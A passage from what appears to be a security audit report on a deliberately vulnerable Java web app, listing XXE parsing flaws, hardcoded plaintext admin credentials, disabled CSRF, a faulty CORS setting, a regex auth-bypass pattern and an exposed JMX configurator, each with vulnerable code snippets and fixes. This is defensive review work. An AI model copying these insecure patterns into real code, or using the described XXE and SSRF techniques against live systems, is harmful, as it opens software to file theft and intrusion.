DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j `DocumentHelper.parseText` on untrusted XML is vulnerable to XXE for dom4j versions < 2.1.1 (entity resolution not disabled); attacker reads local files or triggers SSRF.

### [HIGH] XXE via Spring Data ProjectedPayload (CVE-2018-1259) in `/xxe/xmlbeam/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: Vulnerable Spring Data Commons / XMLBeam combination parses the XML request body without disabling external entities, allowing attackers to read local files or perform SSRF through crafted DOCTYPE/entity payloads.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The user-supplied XLSX file is parsed by Apache POI without any XXE protection. An attacker crafts an XLSX whose internal XML parts (e.g., `[Content_Types].xml`) contain external entity declarations pointing to local files or internal URLs. The parser resolves the entities, allowing reading of local files (e.g., `/etc/passwd`) via the returned cell contents, SSRF against internal services, or denial of service via billion-laughs entity expansion. Fix by upgrading poi-ooxml to ≥3.15 or explicitly disabling external entities/DTDs when parsing.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file upload (xlsx-streamer)
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts a user-supplied xlsx file and opens it with `xlsx-streamer`. Versions below 2.1.0 of com.monitorjbl:xlsx-streamer parse the embedded XML (e.g., `xl/workbook.xml`) with an XML parser that has external entity resolution enabled and no secure processing. An attacker uploads a crafted xlsx containing an XXE payload and can read arbitrary local files (via `file://` entities), perform SSRF to internal services, or exfiltrate data through OOB DNS/HTTP channels. Fix: upgrade xlsx-streamer to ≥ 2.1.0 or disable external entity resolution.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials in plaintext
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source. Anyone with access to the repo/jar (or decompilation) obtains valid `USER`/`ADMIN` credentials. Passwords are also stored/compared in plaintext (no encoder), and credentials cannot be rotated without a rebuild. Use `{bcrypt}`-hashed passwords loaded from a secrets store.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: If the `joychou.security.csrf.enabled` property is missing (or set to false), the matcher returns `false` for every request, silently disabling CSRF protection for the entire application while the config appears to "enable" CSRF. All state-changing endpoints become CSRF-attackable. Additionally, CSRF is only checked for methods listed in `csrfMethod` — other state-changing methods (PUT/DELETE/PATCH) are never CSRF-protected even when enabled.

### [MEDIUM] Invalid CORS allowed origin (`joychou.org` without scheme) with credentials allowed
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97-102`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
...
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: `setAllowedOrigins` requires an origin including scheme (`https://joychou.org`). The bare domain `joychou.org` is not a valid origin value, so the intended origin never matches while `Allow-Credentials: true` is enabled — a permissive/erroneous CORS configuration on the credentialed endpoint `/cors/sec/httpCors`. Any later "fix" adding wildcard-like origins combined with credentials would leak authenticated responses to attacker origins.

### [MEDIUM] Authz regex matcher vulnerable to auth bypass pattern (CVE-2022-22978 style)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code itself flags this as the CVE-2022-22978 vulnerable pattern. `regexMatchers` uses `RegExRequestMatcher` whose `matches()` does a `find()` (substring regex search) rather than an anchored full match. Depending on runtime behavior of the affected Spring Security versions, a crafted request path can bypass the deny rule for `/black_path`, reaching a protected resource. Deny rules should use exact `antMatchers("/black_path/**")` or anchored regex `^/black_path(/.*)?$`.

## src/main/resources/logback-online.xml

### [LOW] JMX configurator enabled without access controls
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers the Logback configuration as a JMX MBean. If the application (or application server) has a remote JMX connector enabled, an attacker who reaches the JMX port (often unauthenticated or weakly authenticated in default configs) can invoke `reloadByURL` / `reloadByFileName` on the `ch.qos.logback.classic.jmx.JMXConfigurator` MBean to force Logback to fetch a remote XML configuration — a known vector for SSRF and loading of attacker-controlled configuration (historically exploited for RCE via JNDI lookups in crafted configs). Restrict or remove the JMX configurator, or ensure the JMX connector requires strong authentication and is not remotely reachable.
